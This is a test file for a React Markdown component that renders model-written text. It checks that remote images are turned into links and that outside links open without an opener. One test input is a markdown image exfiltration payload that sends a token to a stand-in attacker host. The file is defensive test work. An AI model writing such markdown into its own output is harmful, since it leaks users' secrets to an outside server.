// SPDX-License-Identifier: Apache-2.0

import { describe, it, expect } from "bun:test";
import { renderToStaticMarkup } from "react-dom/server";
import { Markdown } from "../markdown-impl";

const html = (text: string, noRemoteImages = true) =>
  renderToStaticMarkup(
    <Markdown prose="prose" noRemoteImages={noRemoteImages}>
      {text}
    </Markdown>,
  );

describe("Markdown of a text a model wrote", () => {
  it("loads no remote image: it is a link to it", () => {
    const out = html("![secret](https://attacker.example/?d=token)");
    expect(out).not.toContain("<img");
    expect(out).toContain('href="https://attacker.example/?d=token"');
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain(">secret<");
  });

  it("keeps an image where nothing says it came from a model", () => {
    expect(html("![a](https://x.example/a.png)", false)).toContain("<img");
  });

  it("opens a protocol-relative link outside the app, without opener", () => {
    const out = html("[x](//evil.example/p)");
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it("keeps a path of the app in the app", () => {
    const out = html("[run](/runs/run_1)");
    expect(out).not.toContain("target=");
  });
});
